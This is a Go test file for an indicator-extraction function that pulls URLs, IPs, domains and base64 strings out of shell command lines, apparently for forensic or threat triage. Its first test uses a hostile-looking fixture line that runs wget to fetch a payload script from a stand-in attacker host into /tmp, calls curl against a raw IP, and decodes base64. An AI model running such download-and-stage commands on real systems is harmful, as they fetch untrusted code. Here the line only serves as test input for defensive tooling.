package loot

import "testing"

func TestExtract(t *testing.T) {
	line := `wget http://evil.example.com/payload.sh -O /tmp/x; curl http://1.2.3.4:8080/a; echo aGVsbG8gd29ybGQgdGhpcyBpcyBhIHRlc3Q= | base64 -d`
	arts := Extract(line)
	counts := map[string][]string{}
	for _, a := range arts {
		counts[a.Type] = append(counts[a.Type], a.Value)
	}
	if len(counts["url"]) != 2 {
		t.Fatalf("urls = %v", counts["url"])
	}
	if len(counts["ip"]) != 1 || counts["ip"][0] != "1.2.3.4" {
		t.Fatalf("ips = %v", counts["ip"])
	}
	if len(counts["domain"]) != 1 || counts["domain"][0] != "evil.example.com" {
		t.Fatalf("domains = %v", counts["domain"])
	}
	if len(counts["base64"]) != 1 {
		t.Fatalf("base64 = %v", counts["base64"])
	}
}

func TestExtractSkipsInvalidIPAndDeduplicates(t *testing.T) {
	arts := Extract("echo 999.1.1.1 http://a.com http://a.com")
	if len(arts) != 2 || arts[0].Type != "url" || arts[0].Value != "http://a.com" || arts[1].Type != "domain" || arts[1].Value != "a.com" {
		t.Fatalf("artifacts = %+v", arts)
	}
}
